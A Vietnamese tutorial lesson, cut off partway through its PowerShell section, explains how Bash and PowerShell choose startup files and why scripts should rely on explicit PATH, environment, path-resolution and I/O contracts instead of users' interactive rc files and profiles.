# Tách cấu hình tương tác khỏi cấu hình dùng cho script

Bạn mở terminal và chạy một lệnh thành công, nhưng cùng lệnh đó lại thất bại trong CI, cron, container hoặc trên máy đồng nghiệp. Trên terminal, `python` đã có trong `PATH`, alias `ll` tồn tại và prompt đầy màu sắc; trong script, executable không được tìm thấy, chương trình đợi nhập mật khẩu hoặc startup file in thêm chữ vào stdout khiến pipeline không đọc được JSON. Nhiều sự cố không nằm ở câu lệnh chính, mà ở việc **trộn cấu hình dành cho người ngồi trước terminal với cấu hình mà chương trình tự động phải dựa vào**.

Bài học thuộc chương **Cấu hình khởi động** của module **OPERATING_SYSTEM_SHELL_AND_ENVIRONMENT**. Chúng ta sẽ làm rõ shell đọc những tệp nào theo chế độ khởi động, thiết kế ranh giới giữa **interactive configuration** và **script configuration**, đồng thời xây dựng những script tự xác định phiên, đường dẫn, biến môi trường, mã thoát và luồng I/O. Những nguyên tắc này liên quan trực tiếp đến Bash, POSIX `sh`, PowerShell, môi trường Windows và CI/CD.

> **Quy tắc trọng tâm:** Profile và rc file phục vụ **trải nghiệm làm việc của người dùng**; script cần **hợp đồng runtime rõ ràng**, xác minh dependency, nhận cấu hình đầu vào có kiểm soát và không ngầm dựa vào alias, prompt, PATH hay các biến chỉ xuất hiện vì một terminal tương tác đã khởi động.

## 1. Hai mục đích sử dụng shell khác nhau

**Shell tương tác** phục vụ người nhập lệnh qua terminal. Nó thường cần prompt dễ đọc, history, completion, alias, màu sắc, phím tắt, plugin và các thông báo chỉ hữu ích với con người.

**Shell chạy script** phục vụ việc thực hiện một chương trình có thể lặp lại. Nó thường cần đường dẫn xác định, dependency rõ, đầu vào chuẩn, khả năng báo lỗi và output được phép đọc bởi ứng dụng khác.

| Tiêu chí | Phiên tương tác | Script và automation |
| --- | --- | --- |
| Đối tượng tiêu thụ output | Người vận hành | CI, chương trình khác, log collector |
| Prompt | Có ích | Thường không cần |
| Alias/phím tắt/completion | Hữu ích để gõ nhanh | Không nên là dependency |
| History và theme | Tùy sở thích người dùng | Không thuộc logic nghiệp vụ |
| `PATH` | Có thể được cá nhân hóa | Cần xác minh và kiểm soát |
| Lệnh hỏi đáp | Chấp nhận được khi có TTY | Phải có chế độ non-interactive rõ ràng |
| Lỗi | Có thể sửa thủ công | Cần exit status, stderr, cleanup và retry policy |
| Cấu hình | Có thể phụ thuộc máy cá nhân | Phải được tài liệu hóa và tái tạo được |
| Bí mật | Không nên in trên prompt/history | Dùng cơ chế secret management, tuyệt đối không in log |

**Tách biệt không có nghĩa không chia sẻ gì.** Một số cấu hình có thể áp dụng cho cả hai môi trường, như đường dẫn cài công cụ đáng tin hoặc locale cần thiết. Điều quan trọng là phải **chủ động quyết định chúng thuộc lớp nào** và bảo đảm script không phụ thuộc ngầm vào file startup tùy ý của người dùng.

## 2. Bốn khái niệm dễ bị trộn lẫn

Một shell có thể được mô tả theo nhiều trục **độc lập**:

- **Interactive** hay **non-interactive**: shell có đang vận hành dưới cơ chế nhận lệnh tương tác không?
- **Login** hay **non-login**: shell có được khởi tạo dưới chế độ login không?
- **Có TTY** hay **không có TTY**: descriptor input/output có kết nối terminal hay không?
- **Có đọc cấu hình startup** hay không: phụ thuộc loại shell, chế độ, option, environment và platform.

Ví dụ một Bash **interactive non-login** vẫn thường đọc `~/.bashrc`. Một Bash **non-interactive login** vẫn có thể đọc startup file của login shell. Một script chạy với stdout gắn terminal **không tự trở thành interactive shell**.

### 2.1. Phân biệt bằng lệnh trong Bash

```bash
# Chỉ Bash: dấu i trong $- gợi ý interactive mode.
case $- in
  *i*) printf 'interactive=yes\n' ;;
  *)   printf 'interactive=no\n' ;;
esac

# Bash: lệnh này báo shell có phải login shell hay không.
if shopt -q login_shell; then
  printf 'login_shell=yes\n'
else
  printf 'login_shell=no\n'
fi

# TTY là một kiểm tra RIÊNG.
if [ -t 0 ]; then printf 'stdin_tty=yes\n'; fi
if [ -t 1 ]; then printf 'stdout_tty=yes\n'; fi
```

`$-` là các option đang có hiệu lực trong shell; kiểm tra `*i*` phổ biến trong Bash. `shopt -q login_shell` là **Bash-specific**, không thuộc POSIX `sh` nói chung. `[ -t 0 ]` hoặc `[ -t 1 ]` chỉ kiểm tra descriptor, không quyết định shell login hay việc có nên đọc dotfile.

### 2.2. Vì sao chỉ dùng `test -t` chưa đủ?

Một công cụ tự động có thể chạy `bash -i` với stdin qua pipe, tức interactive mode nhưng không có TTY. Ngược lại, một script `bash ./build.sh` có thể được chạy từ terminal và stdout là TTY mà vẫn là **non-interactive script**.

Khi cần **ngăn các tính năng interactive-only chạy trong rc file**, nên dựa vào tiêu chí interactive của chính shell, không đoán từ màu terminal hay một biến environment tình cờ.

## 3. Bash chọn startup file như thế nào?

Bash có nhiều nhánh khởi tạo theo cách được gọi. Bảng này mô tả **hành vi thông thường của Bash**; tùy chọn dòng lệnh, môi trường, cách gọi dưới tên `sh` và một số chế độ đặc biệt có thể làm khác đi.

| Kiểu khởi động Bash | File thường được đọc | Điều cần nhớ |
| --- | --- | --- |
| Interactive **login** | `/etc/profile`, rồi **file đầu tiên tồn tại và đọc được** trong `~/.bash_profile`, `~/.bash_login`, `~/.profile` | Không tự mặc định đọc `~/.bashrc` trừ khi profile chủ động source |
| Interactive **non-login** | `~/.bashrc`; hệ thống có thể có cấu hình bổ sung | Thường là nơi đặt prompt/alias/completion |
| Non-interactive **non-login** | Không tự đọc `~/.bashrc`; Bash có thể đọc file được trỏ bởi `BASH_ENV` | Không thiết kế script phụ thuộc rc cá nhân |
| Non-interactive **login** | Cơ chế startup của login shell cùng quy tắc theo chế độ | Tình huống có thể xuất hiện với option `--login` |
| Khi Bash login thoát | Thường đọc `~/.bash_logout` nếu phù hợp | Cleanup phiên login, không phải cấu hình script |
| Bash được gọi như `sh` | Có nhánh tương thích/POSIX riêng | Không dùng ma trận Bash mặc định để khẳng định mọi `/bin/sh` |

Các đường dẫn dưới `~` là ví dụ trong HOME của user hiện tại. Trên các bản phân phối, file toàn hệ thống như `/etc/bash.bashrc` có thể được tải thêm theo cấu hình riêng; **không phải quy tắc portable cho mọi máy**.

### 3.1. Sơ đồ thông thường

```text
                         Bash được khởi chạy
                                 |
                   +-------------+-------------+
                   |                           |
              interactive?                   no
                   |                           |
             +-----+-----+           +---------+---------+
             |           |           |                   |
           login       non-login    login              non-login
             |           |           |                   |
    /etc/profile và   ~/.bashrc   login startup       BASH_ENV nếu có
    một login file                 rules               và được áp dụng
             |           |           |                   |
       người gõ lệnh / prompt    automation phải quản lý
                                  dependency rõ ràng
```

Đây là **sơ đồ giản lược**, không bao phủ Bash chạy trong restricted mode, effective UID/GID khác real UID/GID, remote shell đặc biệt hoặc Bash được gọi với tên `sh`.

### 3.2. Thứ tự các login file không phải “đọc tất cả”

Bash login thường xem thứ tự:

1. `~/.bash_profile`
2. `~/.bash_login`
3. `~/.profile`

và chọn **file đầu tiên phù hợp**, thay vì tự ghép nội dung của cả ba. Một người thay `~/.profile` có thể thắc mắc vì sao không có hiệu lực, trong khi `~/.bash_profile` đang tồn tại và được ưu tiên.

### 3.3. Đừng suy từ tên Terminal app để đoán đúng file

Một terminal emulator có thể cấu hình shell thành login hoặc non-login theo nền tảng và profile. SSH login, macOS Terminal, một tab Linux desktop, VS Code integrated terminal và terminal trong container **không có cùng quy tắc bắt buộc**.

Đừng sửa đồng thời `~/.profile`, `~/.bash_profile` và `~/.bashrc` chỉ vì muốn một alias hoạt động; hãy **xác định shell và chế độ khởi chạy thực tế** trước.

## 4. Chỗ phù hợp cho cấu hình interactive

Trong Bash trên nhiều hệ thống, `~/.bashrc` là nơi cấu hình cho **phiên tương tác non-login**, và thường được source thêm từ profile nếu muốn các phiên login có cùng giao diện.

Những nội dung thường phù hợp:

- `PS1`, `PROMPT_COMMAND`, màu prompt và theme;
- Alias để gõ ngắn hơn;
- Completion cho những công cụ được cài;
- Keybindings/history của shell tương tác;
- Plugin phát triển và logic hiển thị Git/context;
- Lời nhắc người dùng và thông tin chỉ hữu ích với màn hình.

Những nội dung thường **không nên nằm ở vị trí được mọi script nạp**:

- Lệnh `read -p` chờ nhập câu trả lời;
- `select`/menu tương tác;
- `clear` và in banner qua stdout;
- Lệnh network không timeout hoặc cập nhật tự động;
- Câu `cd` làm đổi working directory của caller;
- Thay đổi `set -euo pipefail` hoặc `shopt` bất ngờ;
- `exit` khiến shell gọi script đóng đột ngột;
- Việc tải và thực thi file chưa được xác minh.

### 4.1. Guard interactive ở đầu `~/.bashrc`

Một mẫu Bash đơn giản:

```bash
# Chỉ cấu hình giao diện cho Bash interactive.
case $- in
  *i*) ;;
  *) return ;;
esac

# Những lệnh dưới đây chỉ dành cho phiên Bash interactive.
PS1='\u@\h:\w\$ '
alias ll='ls -l'
```

Cú pháp `return` ở top-level **hợp lệ khi file đang được source**; do đó phù hợp với `~/.bashrc` được Bash đọc như startup file. Nếu người dùng chạy file này trực tiếp như executable script thông thường, `return` ở top-level có thể gây lỗi. Đây là file **dùng để source**, không phải entrypoint.

**Lưu ý:** Nhiều máy đã có cấu hình interactive guard do hệ thống/user cung cấp. Đừng thêm nhiều guard hoặc ghi đè toàn bộ dotfile khi chưa hiểu cấu trúc thực tế.

### 4.2. Đặt guard trước các tác động phụ

```bash
# KHÔNG phù hợp: banner đã in trước khi kiểm tra.
printf 'Welcome to my shell\n'
case $- in *i*) ;; *) return ;; esac
```

Nếu một công cụ đọc `~/.bashrc` trong hoàn cảnh non-interactive đặc biệt, banner đã làm bẩn stdout trước khi guard có cơ hội bỏ qua.

Với các startup file được thiết kế để dùng trong nhiều ngữ cảnh, guard nên đặt **trước** prompt/theme, logging, network và lệnh có thể tác động lên output.

## 5. Bash login profile: dành cho thiết lập phiên, không phải nơi chứa toàn bộ prompt

Một mô hình phổ biến là để `~/.bash_profile` điều phối việc thiết lập môi trường login và khi thích hợp thì nạp cấu hình interactive từ `~/.bashrc`.

Ví dụ **mô hình minh họa**:

```bash
# ~/.bash_profile — ví dụ cho Bash login.
# Chỉ thêm đường dẫn đáng tin, có hợp đồng rõ.
if [ -d "$HOME/.local/bin" ]; then
  case ":$PATH:" in
    *":$HOME/.local/bin:"*) ;;
    *) PATH="$HOME/.local/bin:$PATH" ;;
  esac
  export PATH
fi

# Nạp UI chỉ khi thực sự interactive.
case $- in
  *i*)
    if [ -r "$HOME/.bashrc" ]; then
      . "$HOME/.bashrc"
    fi
    ;;
esac
```

Điều này **không phải mẫu duy nhất**; nó chỉ minh họa việc tách hai trách nhiệm:

- Thiết lập môi trường login có lý do rõ ràng;
- Nạp interactive UI khi cần, không ép script non-interactive nhận prompt và alias.

### 5.1. Thêm `PATH` chỉ một lần

Dùng `case ":$PATH:"` trong ví dụ giúp so khớp theo **ranh giới thành phần** của PATH, tránh thêm trùng trong nhiều trường hợp đơn giản. Nhưng chưa giải quyết mọi trường hợp: thành phần rỗng, đường dẫn tương đương về mặt filesystem, symlink, locale, nền tảng Windows hoặc chính sách không cho thư mục user đứng trước executable hệ thống.

Không tự động thêm `.` hoặc thư mục writable bởi người khác lên đầu `PATH` chỉ để làm lệnh “tiện chạy”. Script quan trọng phải xác minh executable thực và mức độ tin cậy của thư mục tìm kiếm.

## 6. Vì sao script không nên `source ~/.bashrc`?

Một đoạn dễ thấy trong script hỏng trên CI:

```bash
#!/usr/bin/env bash
# Không khuyến nghị:
source "$HOME/.bashrc"

mytool build
```

Script làm vậy thường vì máy người viết chỉ tìm thấy `mytool` sau khi interactive shell đã sửa PATH. Nhưng khi đọc `~/.bashrc`, script cũng có thể nhận:

- Prompt/alias/plugin không liên quan build;
- Lệnh `return` sớm vì script non-interactive, khiến PATH cần thiết **không được thiết lập**;
- `set`/`shopt`/`umask`/`trap` bị thay đổi;
- Banner trên stdout;
- Network request hoặc command cần TTY;
- Hook/credential/config chỉ dành cho người dùng cá nhân;
- Đường dẫn tới executable khác với runner CI.

**Giải pháp đúng không phải bỏ interactive guard.** Hãy đưa những thiết lập **thật sự cần cho script** vào hợp đồng/config riêng và nạp chúng một cách **tường minh, được xác thực**.

### 6.1. Không lấy alias làm dependency

```bash
# ~/.bashrc có thể chứa:
alias deploy='mytool --project example deploy'

# Script KHÔNG nên dựa vào alias này:
# deploy
```

Trong Bash non-interactive, alias expansion thường không được bật theo mặc định; ngay cả khi bật, alias là cấu hình người dùng và có quy tắc parse theo thời điểm đọc dòng. Với automation, hãy dùng câu lệnh đầy đủ hoặc **một function/script/module có API** được nạp rõ ràng.

### 6.2. Không sử dụng `sudo` chỉ để “có PATH giống terminal”

Khi script không tìm thấy chương trình, chạy dưới root/Administrator để thử có thể **làm vấn đề nặng hơn** và thay môi trường theo chính sách `sudo`. Hãy xác định PATH, interpreter, vị trí binary và cách cài dependency chính thức; không tăng đặc quyền để né khác biệt startup config.

## 7. Script non-interactive không tự nhận toàn bộ cấu hình terminal

Những cách gọi sau có thể tạo **ngữ cảnh khác nhau**:

```bash
bash ./build.sh
bash -c 'printf "hello\n"'
bash -i
```

`bash ./build.sh` và `bash -c` thường không đọc `~/.bashrc` theo quy tắc của Bash interactive non-login. `bash -i` yêu cầu chế độ tương tác, có thể in prompt và phát cảnh báo job control khi không có TTY. Dùng `bash -i -c '...'` để chạy một tác vụ tự động chỉ vì thiếu PATH hoặc alias là **giải pháp giòn**, khiến job phụ thuộc dotfile cá nhân.

### 7.1. Shell con nhận môi trường export, không nhận mọi thứ

```bash
LOCAL_ONLY='not-exported'
export APP_MODE='development'

bash -c '
  printf "LOCAL_ONLY=%s\n" "${LOCAL_ONLY-unset}"
  printf "APP_MODE=%s\n" "${APP_MODE-unset}"
'
```

Bash con thường thấy `APP_MODE` nhưng không thấy `LOCAL_ONLY`. **Kế thừa biến environment** không đồng nghĩa nó đã tự chạy `~/.bashrc`. Tên `APP_MODE` phải thuộc hợp đồng script, không tự phỏng đoán ý nghĩa dựa vào profile.

### 7.2. Function và alias không phải API mặc định cho child

```bash
helper() { printf 'interactive helper\n'; }

bash -c 'type helper 2>/dev/null || printf "helper unavailable\n"'
```

Bash có `export -f` để truyền function qua môi trường trong những trường hợp được hỗ trợ, nhưng đó là cơ chế Bash-specific với giới hạn portability và an toàn. Alias trong Bash non-interactive cũng thường không được mở rộng mặc định. Nên dùng executable hoặc thư viện được nạp **có chủ đích**, không phụ thuộc alias/function của terminal người dùng.

## 8. `BASH_ENV`: non-interactive Bash vẫn có thể chạy mã khởi động

Trong chế độ non-interactive thông thường, Bash có thể đọc biến environment `BASH_ENV`, mở rộng tên file và thực thi nội dung file đó như khi source **trước khi chạy lệnh chính**.

```bash
printf 'BASH_ENV=%s\n' "${BASH_ENV-unset}"
```

Nếu giá trị trỏ tới một file có lệnh shell, những Bash con non-interactive phù hợp có thể chạy lệnh đó dù không đọc `~/.bashrc`. Vì vậy, câu “script Bash không bao giờ nạp startup file” là **không chính xác**.

### 8.1. `BASH_ENV` không tìm tên file theo `PATH`

Bash dùng giá trị mở rộng của `BASH_ENV` làm tên file; nó không tìm file đó trong `PATH` như khi tìm chương trình ngoài. Nếu tổ chức chủ động dùng `BASH_ENV`, cần chỉ định đường dẫn đáng tin, version và quyền sở hữu rõ ràng.

### 8.2. Tính an toàn của environment

`BASH_ENV` có thể khiến shell **thực thi mã ngoài dự kiến** trước script. Với job nhạy cảm:

- Kiểm soát nguồn cung cấp biến environment ở runner/service manager.
- Không truyền `BASH_ENV` tùy ý từ input chưa xác minh.
- Không tự dùng nó làm “công tắc import toàn bộ cấu hình người dùng”.
- Kiểm tra các biến có thể ảnh hưởng startup/lookup của những interpreter khác.
- Dùng environment tối thiểu khi yêu cầu mức tái lập và cô lập cao.

Không dùng `unset BASH_ENV` bên trong script như bảo đảm chặn mọi tác động: nếu interpreter đã xử lý `BASH_ENV` **trước khi script bắt đầu**, lệnh unset chạy quá muộn.

### 8.3. Remote shell có những ngoại lệ

Bash ở một số môi trường được `sshd`/remote shell daemon khởi chạy có nhánh xử lý đặc biệt và có thể đọc `~/.bashrc` dù không phải interactive shell thông thường; hành vi phụ thuộc cách gọi và chế độ, đặc biệt nếu Bash được gọi dưới tên `sh`.

Do đó, guard interactive trong rc file vẫn có vai trò giữ stdout sạch cho những lời gọi SSH chạy command. Đừng dựa vào giả định rằng **mọi** `ssh host command` đều luôn đọc hoặc không bao giờ đọc `~/.bashrc`.

## 9. Script configuration phải là hợp đồng rõ ràng

Một script đáng tin cần xác định:

1. **Interpreter** và phiên bản được hỗ trợ.
2. **Đường dẫn executable** hoặc cách tìm dependency qua PATH.
3. **Các tham số CLI** bắt buộc và mặc định hợp lệ.
4. **Environment variables** nào được phép ảnh hưởng kết quả.
5. **File cấu hình** nào được đọc, format gì và ai quản lý.
6. **Thứ tự ưu tiên** giữa CLI, env, file config và giá trị mặc định.
7. **Chính sách lỗi** khi input thiếu, không hợp lệ hoặc file không đọc được.
8. **Mã thoát, stdout và stderr** mà caller có thể dựa vào.
9. **Tác động lên file và process con**, mức quyền và cách cleanup.
10. **Điều kiện TTY**: có được hỏi người dùng hay phải từ chối non-interactive?

| Nguồn | Nên dùng cho | Không nên dùng cho |
| --- | --- | --- |
| `--output` | Đường dẫn output mỗi lượt chạy | Ẩn trong alias terminal |
| `APP_ENV` | Chọn môi trường theo tập giá trị hợp lệ | Suy ra quyền thật chỉ từ nhãn |
| `APP_CONFIG` | Chỉ tới file cấu hình dữ liệu | Tự `source` file từ input không tin cậy |
| `APP_LOG_LEVEL` | Mức log được công bố | In secret ra log |
| `PATH` được quản lý | Tra cứu chương trình trong thư mục tin cậy | Phụ thuộc ngầm `~/.bashrc` |
| `~/.bashrc` | Prompt, alias, completion | Là dependency bắt buộc của build/deploy |

### 9.1. File cấu hình là dữ liệu, không phải mặc nhiên mã shell

```bash
# KHÔNG phù hợp nếu APP_CONFIG do user chưa tin cậy kiểm soát:
# . "$APP_CONFIG"
```

`.` hoặc `source` **thực thi file** trong shell hiện tại. Nó có thể chạy chương trình, sửa PATH, gắn trap hay gọi `exit`. Với JSON/TOML/YAML/INI, dùng parser đúng định dạng; với config đơn giản, cũng cần quy tắc escape, encoding và validate thay vì `eval`.

### 9.2. Thư viện Bash có thể được source nhưng phải đáng tin

```bash
# Chỉ khi file là mã thuộc ứng dụng, đã kiểm tra nguồn gốc:
# source "$script_dir/lib/common.sh"
```

Hợp đồng import nên nói rõ nó có thay `IFS`/`PATH`/`PWD`/`set`/`shopt`/`trap` hay không. Thư viện chỉ cần khai báo hàm không nên tự thực hiện network request hoặc in banner khi được source.

## 10. Script phải giải quyết đường dẫn độc lập với PWD của terminal

Một script chạy được khi bạn đang ở `~/project` nhưng thất bại từ cron hoặc CI có thể đang dùng nhầm `./config.json`. Đường dẫn tương đối được giải quyết theo **current working directory của process**, không tự theo thư mục chứa script.

### 10.1. Đường dẫn script trong Bash

```bash
#!/usr/bin/env bash

script_dir=$(
  CDPATH= cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd -P
) || {
  printf 'ERROR: cannot resolve script directory\n' >&2
  exit 2
}

config_file="$script_dir/config/app.json"
printf 'Config path: %s\n' "$config_file"
```

Mẫu Bash trên dùng `BASH_SOURCE`, `dirname` và subshell của command substitution để không đổi `PWD` của shell gọi. Nó phù hợp những đường dẫn file thông thường nhưng **không tự giải quyết mọi symlink**, và command substitution có thể loại newline cuối output. Nếu tổ chức dùng symlink launcher hoặc pathname bất thường, cần quy tắc xác định đường dẫn thích hợp hơn.

### 10.2. Đừng sửa PWD bằng cách tự `cd` trong rc file

Một câu `cd ~/project` tại startup làm mọi terminal bắt đầu ở một thư mục, nhưng cũng khiến phần mềm gọi shell trong ngữ cảnh đặc biệt dễ **sai nơi ghi file**. Cấu hình thư mục làm việc là trách nhiệm của launcher/script hoặc tham số runtime, không nên là side effect không được báo trước từ profile.

### 10.3. Path của Bash khác POSIX sh và PowerShell

- `BASH_SOURCE` là tính năng Bash, không được bảo đảm ở `/bin/sh`.
- `$0` trong shell script có những trường hợp đặc biệt, nhất là khi script được source.
- PowerShell có `$PSScriptRoot` và `$PSCommandPath` trong ngữ cảnh script/module thích hợp; không cần giả lập `BASH_SOURCE` bằng text substitution.
- Container/CI có thể cung cấp working directory cố định qua cấu hình của runner; nên nêu rõ hợp đồng đó.

**Quy tắc:** Đường dẫn tới dữ liệu của ứng dụng và working directory do người dùng đang đứng là hai thông tin riêng.

## 11. Quản lý `PATH` theo runtime, không theo sở thích terminal

Một script có thể chọn một trong ba chiến lược:

| Chiến lược | Ưu điểm | Giới hạn |
| --- | --- | --- |
| Gọi executable bằng đường dẫn tuyệt đối | Đích chạy rõ | Kém portable giữa các máy |
| Nhận `PATH` qua môi trường và xác minh công cụ | Linh hoạt với CI, container, virtualenv | Có thể chọn executable khác dự kiến |
| Tự đặt một `PATH` đã được phê duyệt | Dễ tái lập trong image cố định | Có thể bỏ sót toolchain khác nền tảng |

Ví dụ cho **một Linux image đã biết**:

```bash
#!/usr/bin/env bash

# Chỉ dùng nếu phù hợp đúng image/runner đang triển khai.
PATH='/usr/local/bin:/usr/bin:/bin'
export PATH

if ! command -v git >/dev/null 2>&1; then
  printf 'ERROR: git is required\n' >&2
  exit 127
fi

git --version
```

Không copy `PATH` trên bừa bãi sang macOS Homebrew, Nix, WSL, MSYS hoặc Windows. Với toolchain chuyên dụng, đường dẫn được quyết định bởi chính môi trường build.

### 11.1. Kiểm tra chương trình thực sự được chọn

```bash
command -v python
type -a python
printf 'PATH=%s\n' "$PATH"
```

`command -v` cho biết cách shell tìm command; `type -a` trong Bash còn có thể báo alias, function, builtins hoặc nhiều executable cùng tên. Với script quan trọng, xác minh version, đường dẫn và nguồn cài, không chỉ kiểm tra “có trả output”.

### 11.2. Tránh đường dẫn không tin cậy ở đầu `PATH`

Nếu script chạy với quyền cao hoặc có access token và thư mục writable bởi người khác nằm trước executable hệ thống trong `PATH`, một lệnh như `tar`/`git` có thể thực thi **chương trình giả mạo**. Phân tách startup config giúp tránh việc tool selection của job phụ thuộc ngẫu nhiên vào dotfile của user.

### 11.3. Kích hoạt virtualenv không phải phần bắt buộc của profile

Một terminal có thể kích hoạt Python virtualenv rồi hiển thị `(venv)`. Script không nên chỉ dựa vào nhãn đó. Có thể gọi executable trong venv bằng đường dẫn **được truyền vào rõ ràng**, hoặc chủ động thiết lập PATH cho job theo hợp đồng.

```bash
# Ví dụ khi project đã cung cấp đường dẫn Python trong venv:
# "$script_dir/.venv/bin/python" -m mypackage
```

Trên Windows, vị trí executable của venv khác; đây là ví dụ Unix. Dù prompt hiện `(venv)`, vẫn nên kiểm tra `command -v python` và version/interpreter ở thời điểm chạy.

## 12. Locale, timezone, `umask` và HOME là cấu hình runtime

Một số biến trạng thái thường bị nhầm là “tự xuất hiện” vì terminal/profile cá nhân đã đặt:

- `LANG`, `LC_ALL`, `LC_CTYPE`: ảnh hưởng locale, encoding, sort và character classes;
- `TZ`: ảnh hưởng timezone của công cụ sử dụng nó;
- `umask`: ảnh hưởng permission mặc định khi tạo file;
- `HOME`/`XDG_CONFIG_HOME`: ảnh hưởng file cấu hình mà công cụ tìm kiếm;
- `TMPDIR`: ảnh hưởng nơi tạo file tạm;
- `PATH`: ảnh hưởng tìm executable;
- `BASH_ENV`: có thể ảnh hưởng mã khởi động non-interactive Bash.

Ví dụ một script sinh output cần byte-order sort ổn định có thể **chọn locale cho một lệnh**:

```bash
LC_ALL=C sort ./input.txt
```

Điều đó có chủ đích, nhưng có thể không phù hợp cho so sánh chuỗi tiếng Việt/Unicode. Không gắn `LC_ALL=C` cho toàn máy chỉ vì một command cần thứ tự byte.

### 12.1. Quyền file và `umask`

```bash
#!/usr/bin/env bash
umask 077
# Các file mới tạo về sau có thể bị giới hạn quyền hơn.
```

Nếu file trên được chạy thành **process con**, `umask` của shell cha không đổi. Nếu cùng câu lệnh được **source** trong phiên đang làm việc, caller sẽ nhận `umask` mới. Vì vậy script độc lập và thư viện được nạp phải có **hợp đồng side effect khác nhau**.

### 12.2. `HOME` là nơi tìm config của công cụ, không phải luôn nguồn đáng tin

Cron, systemd và container có thể đặt `HOME` khác user tương tác. Một công cụ CLI có thể tự đọc token hoặc config dưới `$HOME`, dẫn đến sử dụng credential khác dự kiến.

Hãy khai báo rõ nơi lấy credential và kiểm tra identity/quyền qua cơ chế có thẩm quyền; không dựa vào việc profile cá nhân tình cờ chọn đúng tài khoản.

## 13. Không để startup UI làm bẩn stdout của script

Một startup file in:

```bash
printf 'Welcome to my workspace!\n'
```

có thể làm hỏng một giao thức vốn yêu cầu **một JSON object duy nhất**:

```text
Welcome to my workspace!
{"status":"ok"}
```

Trong automation, cần tách:

| Kênh | Nội dung thích hợp |
| --- | --- |
| stdout | Dữ liệu theo giao thức downstream cần đọc |
| stderr | Chẩn đoán hoặc thông báo lỗi có kiểm soát |
| Exit status | Thành công/thất bại theo contract |
| Prompt/banner | Giao diện cho người ngồi terminal, không thuộc output máy đọc |

### 13.1. Dữ liệu sạch và log tách luồng

```bash
#!/usr/bin/env bash

printf 'INFO: demo completed\n' >&2
printf '{"status":"ok"}\n'
```

Trong terminal hai luồng có thể cùng hiện lên màn hình, nhưng tại cấp descriptor chúng vẫn riêng cho đến khi được redirect. Một banner không nên được phát vào stdout của shell remote hoặc script mà caller đang mong đợi JSON/CSV.

### 13.2. Tránh câu lệnh kiểm tra/lệnh init in output ngoài ý muốn

Một script nạp thư viện hoặc chạy activation tool có thể vô ý in version, lời chào, màu ANSI. Nếu stdout phải machine-readable, yêu cầu **mọi bước chuẩn bị** giữ stdout sạch và đưa chẩn đoán thích hợp sang stderr.

Đừng tùy tiện redirect `2>/dev/null` mọi lệnh để “làm sạch” output, vì bạn có thể làm mất lỗi thật. Thay vào đó sửa thành phần đang in sai kênh hoặc xử lý output của nó theo contract.

## 14. `set -euo pipefail`: quyết định của script, không phải rc file

Trong Bash, nhiều script đặt:

```bash
set -euo pipefail
```

Đây là lựa chọn **đối với chính entrypoint** sau khi hiểu ngữ nghĩa:

- `-e` (*errexit*) có thể khiến shell exit ở một số lệnh nonzero nhưng có nhiều ngoại lệ theo ngữ cảnh `if`, `while`, `&&`/`||`, pipeline;
- `-u` (*nounset*) khiến nhiều tham chiếu biến chưa đặt gây lỗi;
- `pipefail` làm status pipeline phản ánh stage lỗi theo quy tắc Bash, không chỉ stage cuối.

Không đặt `set -euo pipefail` vô điều kiện ở đầu `~/.bashrc` hoặc thư viện dùng chung. Một file được source vào shell caller có thể **thay cách xử lý lỗi của mọi lệnh phía sau**, kể cả lệnh giao diện và tác vụ không liên quan.

### 14.1. Dùng kiểm tra lỗi tường minh khi cần

```bash
if command -v git >/dev/null 2>&1; then
  printf 'git available\n'
else
  printf 'ERROR: git missing\n' >&2
  exit 127
fi
```

Điều kiện `if` trả lời một câu hỏi rõ ràng; không phải hy vọng `set -e` sẽ bắt mọi lỗi. Nếu muốn từ chối biến bắt buộc chưa gán:

```bash
: "${APP_ENV:?APP_ENV is required}"
```

Cú pháp trên là parameter expansion theo kiểu shell với thông báo lỗi, **không** tự xác minh giá trị đã đặt có hợp lệ; cần thêm `case`.

### 14.2. Tránh tác động của script lên shell mẹ

Với script entrypoint:

```bash
bash ./build.sh
```

thay đổi `set`/`umask`/`cd` bên trong Bash con thường không truyền ngược lên shell mẹ. Nếu một người chạy:

```bash
source ./build.sh
```

thì mã script lại chạy **trong shell hiện tại**, có thể đổi option, biến, directory hoặc `exit` cả phiên. Chỉ source những file có **hợp đồng thư viện**; không biến entrypoint thành thư viện một cách tình cờ.

## 15. PowerShell: profile của người dùng khác runtime của script

PowerShell có **profile scripts** để thiết lập phiên theo user và host. Chúng thường tạo prompt, alias, PSReadLine options, import công cụ cá nhân hoặc cấu hình environment phục vụ terminal.

Quan sát profile của session PowerShell:

```powershell
$PROFILE
$PROFILE.CurrentUserCurrentHost
$PROFILE.CurrentUserAllHosts
$PROFILE.AllUsersCurrentHost
$PROFILE.AllUsersAllHosts
```

File profile **có thể chưa tồn tại**. Các đường dẫn thường khác nhau giữa PowerShell 7, Windows PowerShell 5.1, VS Code và host khác; không giả định người dùng nào cũng có cùng file.

### 15.1. Chạy script không nạp profile

Khi `pwsh` có sẵn:

```powershell
pwsh -NoProfile -File ./build.ps1
```

Với Windows PowerShell trên Windows:

```powershell
powershell.exe -NoProfile -File .\build.ps1
```

`-NoProfile` ngăn session mới đọc những profile thông thường. Nó **không xóa environment kế thừa** từ process cha, không bảo đảm module dependency được cài và không làm script trở thành sandbox. Thư viện/module được script import vẫn có thể tạo side effect.

### 15.2. Prompt/alias chỉ là trải nghiệm tương tác

```powershell
# Nội dung thích hợp cho profile tương tác:
function prompt {
    'PS ' + (Get-Location).Path + '> '
}

Set-Alias -Name g -Value Get-ChildItem
```

Một build script nên gọi `Get-ChildItem` hoặc import module API có chủ đích, không trông chờ alias `g` của user. Việc tạo hàm `prompt` chỉ quyết định giao diện, không thay thế input configuration của chương trình.

### 15.3. Parameter hợp lệ thay vì biến profile mơ hồ

```powershell
# build.ps1 — ví dụ minh họa giao diện.
[CmdletBinding()]
param(
    [ValidateSet('dev', 'test', 'prod')]
    [string] $Environment = 'dev',

    [Parameter(Mandatory)]
    [string] $OutputDirectory
)

$ErrorActionPreference = 'Stop'

Write-Verbose ('Environment={0}' -f $Environment)
Write-Output ('OutputDirectory={0}' -f $OutputDirectory)
```

Caller:

```powershell
pwsh -NoProfile -File ./build.ps1 -Environment test -OutputDirectory ./out
```

Ví dụ chỉ in giá trị, **chưa tạo output directory**. Trong ứng dụng thật, validate quyền/path và định nghĩa trạng thái lỗi cho các lệnh native riêng, không giả định `$ErrorActionPreference` bắt toàn bộ native exit code.

### 15.4. `$PSScriptRoot` và working directory

Trong file script/module PowerShell phù hợp:

```powershell
